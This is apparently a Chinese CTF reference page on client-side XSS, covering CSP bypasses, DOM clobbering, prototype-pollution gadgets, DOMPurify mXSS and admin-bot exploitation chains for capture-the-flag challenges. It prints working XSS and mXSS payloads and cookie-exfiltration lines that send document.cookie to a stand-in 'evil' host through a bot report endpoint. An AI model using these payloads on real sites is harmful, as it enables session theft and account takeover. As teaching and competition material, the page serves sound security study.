---
title: CTF Web - 客户端 XSS：CSP 绕过、DOM clobbering 与 mXSS
categories:
  - web
topics:
  - XSS
  - CSP
  - strict-dynamic
  - DOM clobbering
  - 原型链污染
  - DOMPurify
  - mXSS
  - Trusted Types
signals:
  - xss
  - csp
  - nonce
  - dompurify
  - innerHTML
  - document.cookie
  - postMessage
  - trusted-types
load_when: 题目有用户输入回显、admin bot 访问、CSP 头或前端 HTML 渲染，需要 XSS/CSP 绕过/DOM clobbering/原型链污染/mXSS 拿 flag 时加载。
---

# CTF Web - 客户端 XSS：CSP 绕过、DOM clobbering 与 mXSS

> **适用版本**: Chrome 120–133，Firefox 121–135，DOMPurify 3.0–3.2，CSP Level 3，Trusted Types
> **最后更新**: 2026-12-14
> **覆盖**: 三种 XSS 形态与上下文、CSP 指令与 strict-dynamic、JSONP/Angular/base-uri 绕过、DOM clobbering、原型链污染 gadget、DOMPurify mXSS、Trusted Types 与 admin bot 利用链
> **参考**: PortSwigger XSS/CSP、DOMPurify 文档、HackTricks、WHATWG HTML、MDN CSP
> **边界**: XS-Leak 与跨源侧信道见 `knowledge/web-xs-leak.md`；CSRF 与 CORS 配置错误见 `knowledge/web-csrf.md`、`knowledge/web-cors-misconfig.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

先判断「输入落在哪」与「有没有 CSP」：

| 信号 | 含义 | 下一步 |
| --- | --- | --- |
| 参数回显在 HTML 正文 | 反射型 | 试 `<img src=x onerror=...>` |
| 回显在属性里 | 属性上下文 | 闭合引号或 `"` 注入 |
| 回显在 `<script>` 里 | JS 上下文 | 字符串闭合或 `</script>` |
| 回显在 URL 里 | URL 上下文 | `javascript:` 或 `data:` |
| 有 `Content-Security-Policy` | CSP 生效 | 读指令找弱点 |
| 有 admin bot / report 接口 | 存储型或 DOM 型 | 构造「让 bot 访问」的链 |
| 前端用 `innerHTML` | DOM 型 | 找可控的 DOM sink |

判读要点：**CSP 决定「能不能执行」，上下文决定「怎么注入」**。两者都满足才能拿到执行；只有其中一个，就只能做「HTML 注入」或「数据外带」。

```bash
curl -sI http://target/ | grep -i content-security-policy
curl -s 'http://target/?q=<b>x</b>' | grep -o '<b>x</b>'
```

### 现象与推断

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| `<b>` 被原样输出 | 无转义 | 试脚本标签 |
| `<b>` 变成 `&lt;b&gt;` | HTML 转义 | 找属性/JS 上下文 |
| `"` 被转成 `&quot;` | 属性转义 | 用无引号属性或事件 |
| `onerror` 被过滤 | 关键字黑名单 | 换 `onload`/`onanimationstart` |
| CSP 无 `script-src` | 只限制别的指令 | 直接执行 |
| CSP 有 `nonce-` | nonce 白名单 | 找 nonce 泄露或重用 |
| CSP 有 `strict-dynamic` | 信任链传递 | 找「已信任脚本」的 gadget |

推断的关键是「过滤发生在服务端还是浏览器」：服务端转义看输出编码，浏览器过滤看 CSP 与 sanitizer。

## 核心知识点

### 1. 三种 XSS 形态与输出上下文

XSS 的分类不是学术问题，而是「payload 放哪」的问题：

| 形态 | 触发点 | 利用特征 |
| --- | --- | --- |
| 反射型 | 服务端把参数回显到响应 | 需要受害者点链接 |
| 存储型 | 数据落库，页面渲染时输出 | 一次注入，多人触发 |
| DOM 型 | 前端 JS 从「可控源」取数据写入 sink | 服务端日志看不到 payload |
| 自 XSS | 只有自己能触发 | 配合 CSRF/登录态 |
| 盲 XSS | 后台页面渲染 | 需要外带通道 |

**为什么这么排**：前两行是「服务端参与」的两种，区别在「是否落库」；第三行是「纯前端」，payload 不进服务端日志；后两行是「触发范围」的特例。做题顺序：先看回显位置，再看是否落库，最后看是否只有前端处理。

输出上下文有五种：HTML 正文、属性值、`<script>` 内、`<style>` 内、URL。每种对应不同的闭合方式：

- HTML 正文：`<img src=x onerror=alert(1)>`。
- 属性值：`" onmouseover="alert(1)` 或 `"><img ...>`。
- `<script>` 内：`</script><img src=x onerror=...>` 或闭合字符串 `';alert(1)//`。
- `<style>` 内：`</style><img ...>`。
- URL：`javascript:alert(1)` 或 `data:text/html,...`。

`innerHTML` 是 DOM 型 XSS 的核心 sink；`document.write`、`insertAdjacentHTML`、`outerHTML`、`eval`、`setTimeout(string)` 同样是 sink。现代框架的 `dangerouslySetInnerHTML`、`v-html`、`[innerHTML]` 都是「显式打开 sink」。

DOM 型的「源」包括 `location.hash`、`location.search`、`document.referrer`、`window.name`、`postMessage` 数据、`localStorage`。源到 sink 之间若没有净化，就是 DOM XSS。

反射型与存储型的区别只在「数据是否落库」，构造 payload 的方式一致；DOM 型则完全不同——payload 可能以 `#` 片段传递，服务端日志里只有 `GET /` 一条。

判断「是否 DOM 型」的方法：把 payload 放在 `#` 后，服务端响应不变但页面行为变了，就是 DOM 型；再打断点看 `innerHTML` 的调用栈。

### 2. CSP：指令、nonce、hash 与 strict-dynamic

CSP 是「白名单 + 报告」机制，读策略先看 `script-src`：

| 指令 | 作用 | 强弱 |
| --- | --- | --- |
| `script-src 'self'` | 只允许同源脚本 | 中 |
| `script-src 'unsafe-inline'` | 允许内联 | 弱（等于没防） |
| `script-src 'nonce-xxx'` | 只允许带 nonce 的脚本 | 强 |
| `script-src 'sha256-...'` | 只允许 hash 匹配的脚本 | 强 |
| `script-src 'strict-dynamic'` | 信任「已执行脚本」动态插入的脚本 | 强，但有 gadget 风险 |
| `base-uri 'none'` | 禁止改 `<base>` | 防 base 注入 |
| `object-src 'none'` | 禁止插件 | 基础加固 |
| `report-uri`/`report-to` | 上报违规 | 可用于探测 |

**为什么这么排**：前三行是「传统白名单」，强度递增；中间两行是「现代方案」，nonce 与 hash 是「内容绑定」，strict-dynamic 是「信任传递」；后三行是「加固与观测」，不直接决定执行。做题顺序：先看有没有 `unsafe-inline`，再看 nonce 是否可预测，最后看 strict-dynamic 的信任链。

`'unsafe-inline'` 与 nonce/hash 同时存在时，nonce/hash 优先，`unsafe-inline` 被忽略（CSP3）。

`strict-dynamic` 会让「nonce 脚本动态创建的 `<script>`」继承信任；于是攻击面从「注入点」变成「已信任脚本里的 gadget」——比如某个库会把 URL 参数当脚本加载。

`base-uri` 缺失时，注入 `<base href="//evil/">` 能把「相对路径脚本」重定向到攻击者域；这是「有 CSP 但没 base-uri」时的经典绕过。

CSP 的 `report-uri` 会把违规上报到指定地址；攻击者可以通过「故意触发违规」探测策略细节，但 CTF 里更常见的是「用报告接口做外带通道」。

CSP 的「回退」机制：`script-src-elem`/`script-src-attr` 优先于 `script-src`；只配了 `script-src` 时，内联属性事件被 `script-src-attr` 的回退覆盖，但 `'unsafe-hashes'` 缺失时 hash 不能用于事件属性。

`frame-ancestors` 与 `X-Frame-Options` 管「能不能被嵌」，与 XSS 执行无关，但会决定「点击劫持」路线是否可行。

### 3. CSP 绕过：JSONP、Angular、CDN 与 dangling markup

「白名单里的域」不等于「安全」：

| 绕过 | 条件 | 原理 |
| --- | --- | --- |
| JSONP 回调 | 白名单域有 JSONP 端点 | `callback=alert(1)` |
| Angular 库 | 白名单域托管 Angular | `ng-app` + 表达式 |
| 开放重定向 | 白名单域可跳转 | 跳到 `javascript:` |
| CDN 上的旧库 | 白名单域有已知 gadget | 版本漏洞 |
| `base-uri` 缺失 | 无 `base-uri` | 改 base 指向攻击者 |
| `object-src` 缺失 | 允许插件 | Flash/PDF 历史技巧 |
| `script-src` 通配符 | `*.example.com` | 找子域接管 |
| 报告接口外带 | `report-to` | 用违规上报带数据 |

**为什么这么排**：前两行为「JSONP/Angular」是经典白名单 gadget；中间两行为「跳转与旧库」依赖目标配置；后四行为「缺失指令与旁路」。做题顺序：先列白名单域，再逐个找「能执行代码」的端点。

JSONP 的本质是「响应是 JS，且回调名可控」；`callback=alert(1)//` 会让响应变成 `alert(1)//({...})`，直接执行。

Angular 的 `ng-app` + `{{ }}` 在「允许内联」或「CSP 未覆盖」时可用；CSP 有 nonce 时，Angular 的「自动启动」需要 `ng-csp` 属性才能工作。

`dangling markup` 不是执行，而是「让浏览器把后续 HTML 当属性值」：`<img src='//evil/?` 会把后面的内容（含 CSRF token）带到攻击者域；在「XSS 被 CSP 挡住」时，它是拿数据的手段。

`script-src 'self'` 下的「同源 JSON 端点」也可能被当脚本：若端点返回 `{"a":1}`，直接 `<script src>` 会语法错误；但「返回 JSONP 或 `[1,2]`」的端点可被利用。

`nonce` 的常见泄露路径：页面源码里的 `nonce="..."`、`data-nonce` 属性、`report` 请求头；同源 XSS 下直接读 `document.querySelector('script').nonce` 即可。

`base` 注入在「有 nonce 但没 `base-uri`」时特别有效：`<base href="//evil/">` 会让页面里所有相对路径的脚本/图片指向攻击者域，若脚本是「相对路径加载」的，直接执行。

### 4. DOM clobbering：用 HTML 覆盖 JS 变量

DOM clobbering 利用「`id`/`name` 会变成全局变量」：

| 目标 | 构造 | 效果 |
| --- | --- | --- |
| 覆盖 `window.x` | `<a id=x>` | `x` 指向元素 |
| 覆盖 `document.x` | `<form id=x>` | 同上 |
| 覆盖「函数调用」 | `<img name=x>` | `x` 变成 HTMLCollection |
| 覆盖 `config.url` | `<form id=config><input name=url>` | 多级属性 |
| 覆盖 `defaultView` | 嵌套 form | 影响 `ownerDocument` |
| 覆盖 `attributes` | `<a id=x name=attributes>` | 干扰 sanitizer |

**为什么这么排**：前两行是「单层覆盖」，最简单；中间两行是「多层覆盖」，能伪造对象；后两行是「干扰安全代码」，是绕过的关键。做题顺序：先看代码里「有没有直接用全局变量」，再构造同名元素。

HTML 规范规定：`id` 与 `name` 会成为 `window` 的属性，`document` 上的同名属性也会被「具名访问」覆盖；`<form>` 的 `name` 还会生成 `document.forms` 的条目。

多级 clobbering 用 `<form id=a><input name=b>`：`a.b` 指向 input；这能伪造「配置对象」，骗过 `if (config.url) location = config.url` 这类代码。

`<a id=x name=y>` 的 `toString` 返回 `[object HTMLAnchorElement]`，`x.toString()` 会得到 URL；若代码把 `x` 当字符串拼接，结果不可控但「不报错」，足以绕过类型检查。

sanitizer 的「属性白名单」挡不住 clobbering：`id`/`name` 是合法属性，DOMPurify 默认允许。

clobbering 的「检测」：在控制台里看 `window.<name>` 是否被元素覆盖；若代码里用了「未声明的全局变量」，同名元素会顶替它。

「两层覆盖」能伪造「对象 + 属性」：`<form id=cfg><input name=url value=//evil></form>` 让 `cfg.url.value` 为 `//evil`；若代码写 `cfg.url` 当字符串，得到 `[object HTMLInputElement]`，`toString` 后仍是原始值。

clobbering 常与「sanitizer 允许 `id`」配合：先注入带 `id` 的标签，再让「后续脚本」读全局变量，形成「无脚本执行」的 XSS。

### 5. 原型链污染到客户端 XSS

客户端原型污染常来自「深合并」库，链到 sink 后执行：

| 污染点 | gadget | 结果 |
| --- | --- | --- |
| `Object.prototype.innerHTML` | 库把对象写进 `innerHTML` | XSS |
| `Object.prototype.src` | 库设置 `script.src` | 加载恶意脚本 |
| `Object.prototype.href` | 库设置 `a.href` | `javascript:` |
| `Object.prototype.data` | 库把对象当「模板数据」 | 注入 HTML |
| `Object.prototype.csp` | 库读配置 | 关闭 CSP 报告 |
| `Object.prototype.srcdoc` | iframe 场景 | 执行 |

**为什么这么排**：前两行是「直接写 DOM」的 gadget，最常见；中间两行是「间接」路径；后两行是「影响安全配置」。做题顺序：先找「可控的 merge」，再找「把对象写进 DOM」的库。

`location.hash` 解析、`URLSearchParams` 转对象、`JSON.parse` 后的 merge 都可能污染；`qs`、`lodash.merge`、`deep-extend` 是常见入口。

污染成「函数」不可能（`__proto__` 只能赋值），但可以污染「配置项」，让库自己把它当 HTML/URL 用。

客户端的 `Object.freeze(Object.prototype)` 能挡住大部分污染；但 CTF 里常故意不开。

客户端原型污染的入口比服务端少：`location.search` 解析、`JSON.parse` 后 merge、`postMessage` 收到对象后递归合并。看到「前端把 URL 参数转成对象并 merge」就要警觉。

污染成 `innerHTML` 后，任何「把配置对象写进 DOM」的代码都会执行；典型是「模板引擎把 `props` 展开成属性」或「错误处理把 `err.message` 写进 `innerHTML`」。

`sanitize` 之后再污染也能绕过：若代码先净化字符串、再 merge 配置、最后 `innerHTML`，污染发生在「净化之后」，sanitizer 完全不起作用。

检测客户端污染的最快方式：在控制台执行 `Object.prototype.x = 1`，看页面是否出现异常（某些库会遍历原型）；再对可疑库做「构造 merge 输入 + 观察 DOM」的差分测试。

原型污染与 DOM clobbering 的组合：clobbering 覆盖「配置对象」，污染补上「配置项缺失的默认值」，两者叠加能绕过「先检查后使用」的校验。

### 6. mXSS 与 sanitizer：DOMPurify 的边界

mXSS 是「净化后又被浏览器重新解析成 HTML」：

| 类型 | 原理 | 例子 |
| --- | --- | --- |
| 解析器差异 | 净化用 A 解析器，渲染用 B | `<math><mtext>` |
| 命名空间切换 | SVG/MathML 的 foreign content | `<svg><style>` |
| 序列化往返 | `innerHTML` 再解析 | `<noscript>` |
| 注释拆分 | 注释里藏标签 | `<!--><img>` |
| 实体二次解码 | `&amp;lt;` 变 `<` | 属性值 |
| 模板内容 | `<template>` 内容不立即解析 | 延迟执行 |

**为什么这么排**：前两行是「解析器/命名空间」差异，是 mXSS 的根因；中间两行是「序列化与注释」技巧；后两行是「实体与模板」的边角。做题顺序：先确认 sanitizer 版本，再试「命名空间」与「注释」。

DOMPurify 的 `<math><mtext>` 系列（2024 年前后多次修复）依赖「MathML 的 `mtext` 里允许 HTML」这一解析差异；版本低于 3.x 的某些补丁时可用。

`<svg><style>` 会让内容被当 CSS 解析，`</style>` 之后的 HTML 可能被「重新打开」。

`innerHTML` 的「序列化再解析」是 mXSS 的温床：sanitizer 输出字符串，页面再 `innerHTML` 一次，两次解析结果不同。

DOMPurify 3.x 默认 `SAFE_FOR_XML`、`RETURN_TRUSTED_TYPE` 等选项会影响行为；CTF 里常自定义 `ALLOWED_TAGS`，配错就出洞。

`<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">` 这类「多命名空间嵌套」是 mXSS 的经典结构：净化时被当文本，渲染时被重新解析成标签。

`<svg><p><style><a id="</style><img src=x onerror=alert(1)>">` 是另一类：SVG 的 `style` 与 HTML 的 `style` 解析规则不同，导致「净化后」的字符串再次解析时闭合关系改变。

检测 mXSS 的方法：把 sanitizer 输出当作字符串，再 `innerHTML` 一次，比较「第一次解析」与「第二次解析」的 DOM 结构；结构不同就有 mXSS 风险。

### 7. Trusted Types 与 admin bot 利用链

Trusted Types 把「字符串到 sink」变成「必须传 TrustedHTML」，但绕过仍存在：

| 场景 | 绕过 | 前提 |
| --- | --- | --- |
| 默认策略 | `trustedTypes.createPolicy` 泄露 | 页面有 `default` 策略 |
| 关闭 | meta 标签/配置 | 页面可控 |
| 兼容模式 | 旧 API | 浏览器未强制 |
| DOM clobbering | 覆盖策略对象 | 有全局变量 |
| 服务端渲染 | 直接输出 HTML | 不经 client sink |

**为什么这么排**：前两行是「策略本身」的弱点；中间两行是「实现/环境」的弱点；最后一行是「绕过客户端」。做题顺序：先看有没有 `require-trusted-types-for 'script'`，再找 `default` 策略。

admin bot 题的典型链路是：注入存储型 XSS → report 接口触发 bot → bot 带着 admin cookie 访问 → 用 `fetch('/flag')` 读数据 → 外带到攻击者域。

bot 的「访问范围」决定 payload 形态：只访问「提交的 URL」时，payload 要在该页面执行；访问「站点首页」时，payload 要在首页触发。

外带通道按「可靠性」排序：`fetch` 到攻击者域 > `img.src` > `location` 跳转 > `postMessage` 到 opener。CSP 的 `connect-src` 会限制 `fetch`，`img-src` 限制图片。

bot 常有「超时」与「只访问一次」，payload 要「一次成功」：先读数据再外带，避免多步依赖。

bot 的「浏览器」决定 payload 兼容性：Puppeteer/Playwright 用 Chromium，老 payload（`vbscript:`、`<isindex>`）无效；CSP 的 `strict-dynamic` 在 Chromium 里行为一致。

「读数据」的两种目标：`document.cookie`（若 `HttpOnly` 则不可读）与「同源接口」（`fetch('/api/flag')`）；前者简单，后者要处理 CSP 的 `connect-src`。

外带成功的判据是「攻击者域收到请求」，不是「页面弹窗」；bot 环境没有人工看弹窗，`alert` 只会卡住脚本。

## 攻击链与解题流程

### Step 1：确认回显与上下文

**前置条件**：目标可访问；有可控参数。

**命令**：

```bash
curl -s 'http://target/?q=<b>probe</b>' | grep -o '<b>probe</b>'
curl -s 'http://target/?q="probe' | grep -o 'probe'
```

**预期输出**：确认输入是否被转义、落在哪个上下文。

**失败分支**：

- 完全被过滤 → 换参数或换编码。
- 只在 JS 里出现 → 看是否在字符串内。
- 无回显 → 可能是 DOM 型，看前端源码。

上下文判断错，payload 全废：属性里要闭合引号，JS 里要闭合字符串，URL 里要换协议。

### Step 2：读 CSP 与前端代码

**前置条件**：已确认回显。

**命令**：

```bash
curl -sI http://target/ | grep -i content-security-policy
curl -s http://target/ | grep -oE '<script[^>]*src="[^"]+"' | head
```

**预期输出**：拿到 CSP 指令与脚本清单，判断是否允许内联、白名单域有哪些。

**失败分支**：

- 无 CSP → 直接执行。
- CSP 只在部分页面 → 换页面注入。
- 脚本被混淆 → 找 sink 与 source。
- CSP 只在部分页面 → 换页面注入。

读 CSP 要「逐指令看」：`script-src` 决定执行，`connect-src` 决定外带，`img-src` 决定图片通道，`base-uri` 决定是否可注入 base。只看 `script-src` 常导致「payload 能执行但带不出数据」。

CSP 的「白名单域」要逐个看：有没有 JSONP、有没有旧库、有没有开放重定向。

### Step 3：构造执行 payload

**前置条件**：已知上下文与 CSP。

**命令**：

```bash
# 无 CSP
curl -s 'http://target/?q=<img src=x onerror=alert(document.domain)>'
# 有 nonce（假设 nonce 可预测或泄露）
curl -s 'http://target/?q=<script nonce="abc">alert(1)</script>'
```

**预期输出**：浏览器执行，弹窗或发起请求。

**失败分支**：

- 被 CSP 拦 → 换白名单 gadget（JSONP/Angular）。
- 被 sanitizer 清 → 试 mXSS。
- 事件被过滤 → 换 `onload`/`onanimationstart`。

payload 要「最小可执行」：先 `alert(1)` 确认，再换成「读数据 + 外带」。

### Step 4：admin bot 触发与外带

**前置条件**：有 report 接口或 bot。

**命令**：

```bash
curl -s -X POST http://target/report -d 'url=http://target/?q=<script>fetch("//evil/?"+document.cookie)</script>'
```

**预期输出**：bot 访问后，攻击者域收到 cookie 或 flag。

**失败分支**：

- bot 不访问 → 检查 URL 白名单与协议。
- 外带被 CSP 拦 → 换 `img` 或 `location`。
- 只访问一次 → payload 要「一次成功」。

report 接口的「URL 白名单」是常见坑：只允许 `http://target/` 开头的地址，payload 必须放在目标站的可控页面里，不能直接用 `data:` 或外部域。

bot 的「登录态」来自「预先登录的浏览器上下文」，payload 不需要自带凭据；但 `SameSite` 会限制跨站请求携带 cookie，外带要用「同站跳转」而非「跨站 fetch」。

bot 题的「域名白名单」常只允许「同源 URL」，payload 要放在「目标站内的存储点」。

### Step 5：验证与固化

**前置条件**：已拿到数据。

**命令**：

```bash
curl -s http://target/ | grep -o '<img src=x onerror=[^>]*>'
```

**预期输出**：payload 稳定存在，重复触发仍有效。

**失败分支**：

- 只成功一次 → 数据被清理，改用「不落库」的反射链。
- 读不到 flag → 换接口或换权限。
- 被 WAF 拦 → 编码或拆分。

验证阶段要「用最小 payload 复现」，并记录「bot 的访问路径」，方便换环境时调整。

固化的「外带」模板：`fetch('//evil/?'+btoa(document.cookie))` 或 `new Image().src='//evil/?'+document.cookie`；后者不受 `connect-src` 限制但受 `img-src` 限制。

若 bot 只回显「控制台输出」，用 `console.log` 配合「页面标题」或「DOM 文本」也能验证，不一定非要外带。

## 常见变体与绕过

- **事件黑名单**：`onload`、`onanimationstart`、`onfocus`。
- **标签黑名单**：`<svg>`、`<math>`、`<details>`。
- **`javascript:` 被拦**：`data:`、`vbscript:`（旧 IE）。
- **CSP `script-src 'self'`**：同源 JSONP。
- **CSP nonce**：nonce 泄露、重用、`<base>` 注入。
- **CSP `strict-dynamic`**：已信任脚本的 gadget。
- **DOMPurify**：mXSS、配置错误。
- **Trusted Types**：默认策略泄露。
- **DOM clobbering**：覆盖全局变量。
- **原型污染**：污染 DOM 配置。
- **dangling markup**：CSRF token 外带。
- **UTF-7/编码**：旧浏览器场景。

## 工具与脚本模板

- **Burp Suite**：拦截与重放。
- **XSStrike**：自动化探测。
- **DOMPurify**：本地验证净化效果。
- **Chrome DevTools**：调试 DOM。
- **`curl`**：最小化复现。
- **CSP Evaluator**：策略评估。
- **`node` + `jsdom`**：本地跑 DOM 逻辑。
- **`playwright`**：自动化 bot 行为。
- **`ngrok`/`requestbin`**：外带接收。
- **`gau`/`wayback`**：找历史端点。
- **`nuclei`**：批量探测。
- **自写脚本**：见下，生成 DOM clobbering 探测页。

```python
#!/usr/bin/env python3
"""只读：打印常见 DOM clobbering 构造与其覆盖的全局名。"""
CASES = [
    ('<a id=x>', 'window.x'),
    ('<form id=c><input name=url>', 'window.c.url'),
    ('<img name=y>', 'window.y (HTMLCollection)'),
]


def main():
    for html, target in CASES:
        print(f"{target:32} <- {html}")


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 上下文判断错 | payload 原样显示 | 看回显位置 |
| 忽略 CSP | 执行被拦 | 先读策略 |
| `onerror` 被过滤 | 事件不触发 | 换事件名 |
| nonce 写死 | 执行失败 | 找泄露或重用 |
| bot 不访问 | 以为 payload 错 | 检查 URL 白名单 |
| 外带被拦 | 无请求到达 | 换通道 |
| sanitizer 版本旧 | mXSS 不生效 | 对齐版本 |
| 只测一种浏览器 | 结果不一致 | 用目标浏览器 |

## 进阶方向

- CSP 的「信任链」与第三方 gadget。
- mXSS 的解析器差异研究。
- Trusted Types 的绕过与策略泄露。
- DOM clobbering 的自动化发现。
- bot 的「环境指纹」与反检测。

## 参考来源

- [PortSwigger: Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting) — 访问于 2026-12-14
- [PortSwigger: CSP](https://portswigger.net/web-security/cross-site-scripting/content-security-policy) — 访问于 2026-12-14
- [MDN: Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP) — 访问于 2026-12-14
- [DOMPurify](https://github.com/cure53/DOMPurify) — 访问于 2026-12-14
- [HackTricks: XSS](https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting) — 访问于 2026-12-14
- [WHATWG HTML: named access on window](https://html.spec.whatwg.org/multipage/window-object.html#named-access-on-the-window-object) — 访问于 2026-12-14
- [Trusted Types](https://web.dev/articles/trusted-types) — 访问于 2026-12-14
- [CSP Evaluator](https://csp-evaluator.withgoogle.com/) — 访问于 2026-12-14
